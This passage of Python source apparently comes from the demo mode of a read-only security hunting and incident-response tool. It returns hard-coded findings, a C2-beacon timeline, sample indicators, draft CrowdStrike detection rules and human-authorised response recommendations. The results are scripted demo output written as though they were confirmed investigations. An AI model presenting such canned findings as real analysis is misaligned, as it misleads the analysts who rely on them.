            [], ev[2:3] or ev, [{"type": "host", "value": "OPS-WS-012"}],
        ))
        timeline = [
            {"timestamp": "2026-12-22T10:01:00Z", "description": "updater.exe starts from AppData\\Local\\Temp on OPS-WS-007.", "host": host, "actor": user, "evidence_ids": ev[:1]},
            {"timestamp": "2026-12-22T10:01:02Z", "description": "Unsigned version.dll loaded from the same Temp directory.", "host": host, "actor": user, "evidence_ids": ev[:1]},
            {"timestamp": "2026-12-22T10:01:12Z", "description": "First HTTPS connection to telemetry-sync-update.com (193.32.162.90:443).", "host": host, "actor": user, "evidence_ids": ev[:2]},
            {"timestamp": "2026-12-22T10:11:13Z", "description": "Third connection confirming a five-minute beacon cadence.", "host": host, "actor": user, "evidence_ids": ev[:2]},
        ]
        detections = [
            {"type": "scheduled_search", "target_platform": "CrowdStrike Falcon NG-SIEM", "language": "crowdstrike_cql", "title": "Unsigned DLL loaded from user Temp directory", "rule_text": "#event_simpleName=ImageLoad\n| ImageLoaded=/.*\\\\AppData\\\\Local\\\\Temp\\\\.*\\.dll$/i\n| SignatureStatus!=Valid\n| table([@timestamp, ComputerName, UserName, ImageFileName, ImageLoaded, SignatureStatus])", "summary": "DLL sideloading hunt rule draft; validate SignatureStatus values in your tenant."},
            {"type": "correlation_rule", "target_platform": "CrowdStrike Falcon NG-SIEM", "language": "crowdstrike_cql", "title": "Beacon-like periodic connections from user-writable path", "rule_text": "Count NetworkConnect events by ComputerName and DomainName in 15-minute buckets; alert when ImageFileName contains \\AppData\\Local\\Temp\\ and count >= 3 with regular intervals.", "summary": "Frequency-analysis correlation draft; requires baseline tuning."},
        ]
        gaps = [
            {"data_source": "Proxy / TLS metadata", "gap": "Only EDR-observed connections were reviewed; JA3/JA4 and HTTP metadata are missing.", "impact": "Full C2 protocol characterisation is not possible.", "recommendation": "Query proxy and DNS logs for telemetry-sync-update.com across the estate."},
        ]
        outcome = "escalated"
        root_cause = "A sideloaded unsigned version.dll loaded by updater.exe from a user Temp directory established periodic HTTPS command-and-control with telemetry-sync-update.com."
        impact = "Confirmed C2 channel on OPS-WS-007; data exfiltration and lateral movement are not yet evidenced."
        response_actions = [
            {"action": "isolate_host", "target": host, "rationale": "Stop C2 beaconing and preserve endpoint state.", "blast_radius": "User loses network access on OPS-WS-007.", "rollback": "Release isolation after memory capture and reimage.", "executed": False, "requires_human_authorisation": True},
            {"action": "block_domain", "target": "telemetry-sync-update.com", "rationale": "Prevent other hosts from contacting the C2 domain.", "blast_radius": "Low; confirm no approved software uses it.", "rollback": "Remove the domain from the block list.", "executed": False, "requires_human_authorisation": True},
        ]

    return {
        "scenario": sc,
        "findings": findings,
        "entities": entities,
        "timeline": timeline,
        "coverage_gaps": gaps,
        "detection_proposals": [{**d, "source_finding_ids": ["F1"]} for d in detections],
        "new_hypotheses": [
            "Did any other host resolve or contact the confirmed infrastructure in the last 30 days?",
            "Did the affected identity authenticate to other systems after the confirmed activity?",
        ],
        "outcome_recommendation": outcome,
        "severity_recommendation": severity,
        "root_cause": root_cause,
        "impact": impact,
        "response_plan": {
            "notes": "Recommendations only. Volk is read-only and cannot execute containment. Each action requires human authorisation in the source platform.",
            "actions": response_actions,
        },
        "intel": intel,
        "evidence_ids": all_ev,
        "benchmark_checks": {
            "expected_techniques": s["technique_ids"],
        },
    }


def _report(case: dict[str, Any], analysis: dict[str, Any]) -> dict[str, Any]:
    sc = analysis.get("scenario") or _scenario(case)
    s = SCENARIOS[sc]
    title = case["title"]
    host, user = PRIMARY_HOST[sc]
    findings = analysis.get("findings") or []
    primary = findings[0] if findings else {}
    escalated = analysis.get("outcome_recommendation") == "escalated"
    generated = utcnow()
    exec_summaries = {
        ("hunt", "encoded_powershell"): "The hunt confirmed that a finance workstation was compromised through a malicious document that silently downloaded and executed a payload. The activity is assessed as confirmed malicious and is recommended for escalation to Incident Response. Detection and visibility improvements are recorded below.",
        ("hunt", "lsass_access"): "The hunt confirmed credential-dumping activity on a finance workstation, where an actor attempted to extract reusable credentials from operating system memory. The recommended outcome is escalation to Incident Response; containment remains a human decision.",
        ("hunt", "web_shell"): "The hunt confirmed that an internet-facing web server was compromised through a malicious upload, allowing command execution and download of a second-stage script. The recommended outcome is escalation to Incident Response; containment remains a human decision.",
        ("hunt", "impossible_travel"): "The hunt confirmed that a finance user's account was accessed from an unusual location after an MFA fatigue attempt, and a hidden mailbox forwarding rule was created. The recommended outcome is escalation to Incident Response; containment remains a human decision.",
        ("hunt", "c2_beacon"): "The hunt confirmed that an operations workstation is communicating with an untrusted external service after loading an unsigned library. The recommended outcome is escalation to Incident Response; containment remains a human decision.",
        ("incident", "web_shell"): "This incident concerns a compromised internet-facing web server, WEB-PROD-03. Analysis confirms a malicious upload that allowed command execution and download of a second-stage script affecting user www-data. Response recommendations are recorded for human authorisation; no containment action was executed by Volk.",
        ("incident", "impossible_travel"): "This incident concerns the compromised finance account of a.novak. Analysis confirms access from an unusual location after an MFA fatigue attempt and creation of a hidden external mailbox forwarding rule. Response recommendations are recorded for human authorisation; no containment action was executed by Volk.",
        ("incident", "encoded_powershell"): "This incident concerns a finance workstation compromised through a malicious document that led to unauthorised code execution and outbound communication. Response recommendations are recorded for human authorisation; no containment action was executed by Volk.",
        ("incident", "lsass_access"): "This incident concerns credential-dumping activity on a finance workstation. Response recommendations are recorded for human authorisation; no containment action was executed by Volk.",
        ("incident", "c2_beacon"): "This incident concerns an operations workstation communicating with an untrusted external service. Response recommendations are recorded for human authorisation; no containment action was executed by Volk.",
    }
    if case["kind"] == "hunt":
        exec_summary = exec_summaries.get((case["kind"], sc)) or "The hunt confirmed suspicious activity requiring review. The recommended outcome is escalation to Incident Response; containment remains a human decision."
        technical_summary = (
            f"Three read-only queries were planned: primary behaviour, corroboration, and a benign control. "
            f"Finding {primary.get('id')} is {primary.get('status')} with {primary.get('confidence')} confidence and cites {len(primary.get('evidence_ids') or [])} evidence record(s). "
            f"Assessment: {primary.get('summary')}"
        )
        customer_notice = (
            f"We identified suspicious activity on {host} associated with user {user}. "
            f"The activity is consistent with the behaviour described in the hunt hypothesis and has been confirmed in endpoint telemetry. "
            f"We have escalated the matter to Incident Response for containment decisions; Volk has taken no action on the environment. "
            f"Please preserve relevant logs and avoid contacting the user directly until Incident Response approves. "
            f"The next update will follow the Incident Response cadence after scoping is complete."
        )
        recommendations = [
            "Escalate to Incident Response and create a linked incident; preserve evidence before any containment.",
            "Validate and deploy the detection proposals only after testing against a benign baseline in your own tenant.",
            "Close the recorded visibility gaps before treating the hunt as exhaustive.",
        ]
    else:
        exec_summary = exec_summaries.get((case["kind"], sc)) or "This incident concerns confirmed malicious activity requiring human review and response. No containment action was executed by Volk."
        technical_summary = f"{analysis.get('root_cause', '')} {analysis.get('impact', '')}".strip()
        customer_notice = (
            f"We are investigating a security incident affecting {host} and user {user}. "
            f"Our analysis confirms {primary.get('title', 'malicious activity')}. "
            f"Containment actions are being reviewed and require human authorisation before execution. "
            f"Please preserve logs and avoid contacting the user until Incident Response approves. "
            f"We will provide the next update after the containment decision and scoping are complete."
        )
        recommendations = [
            "Review and authorise (or reject) each containment recommendation in the source platform; Volk cannot execute it.",
            "Preserve volatile evidence before isolation or remediation where feasible.",
            "Validate detection proposals and close visibility gaps identified in this report.",
        ]
    return {
        "generated_at": generated,
        "generator": "demo-methodology-v1" if True else "",
        "executive_summary": exec_summary,
        "technical_summary": technical_summary,
        "customer_notice": customer_notice,
        "recommendations": recommendations,
        "next_steps": (analysis.get("new_hypotheses") or [])[:3],
        "outcome_recommendation": analysis.get("outcome_recommendation"),
        "severity_recommendation": analysis.get("severity_recommendation"),
        "confidence": "high" if escalated else "medium",
    }


def plan_hunt(case: dict[str, Any], connector: dict[str, Any] | None, allowed_mcp_tools: list[dict[str, Any]]) -> dict[str, Any]:
    return _plan(case, connector, allowed_mcp_tools)


def plan_ir(case: dict[str, Any], connector: dict[str, Any] | None, allowed_mcp_tools: list[dict[str, Any]]) -> dict[str, Any]:
    p = _plan(case, connector, allowed_mcp_tools)
    p["plan"]["scope_plan"] = [
        "Confirm the alert context and the primary affected host or identity.",
        "Sweep for the same behaviour across the estate using the primary query.",
        "Establish a benign baseline before concluding.",
        "Enrich extracted indicators with enabled threat-intelligence providers.",
    ]
    return p


def _quote(finding: dict[str, Any], evidence: list[dict[str, Any]]) -> list[dict[str, Any]]:
    """The most telling field of the first row this finding cites."""
    by_id = {e["id"]: e for e in evidence}
    for eid in finding.get("evidence_ids") or []:
        row = next(iter((by_id.get(eid) or {}).get("rows") or []), None)
        texts = {k: v for k, v in row.items() if isinstance(v, str) and v} if isinstance(row, dict) else {}
        if texts:
            field = next((k for k in texts if "command" in k.lower()), max(texts, key=lambda k: len(texts[k])))
            return [{"evidence_id": eid, "row_index": 0, "field": field, "quote": texts[field][:300]}]
    return []


def analyze(case: dict[str, Any], evidence: list[dict[str, Any]], intel: list[dict[str, Any]]) -> dict[str, Any]:
    result = _analysis(case, evidence, intel)
    for f in result["findings"]:
        f["evidence_quotes"] = f["evidence_quotes"] or _quote(f, evidence)
    return result


def make_report(case: dict[str, Any], analysis: dict[str, Any]) -> dict[str, Any]:
    return _report(case, analysis)
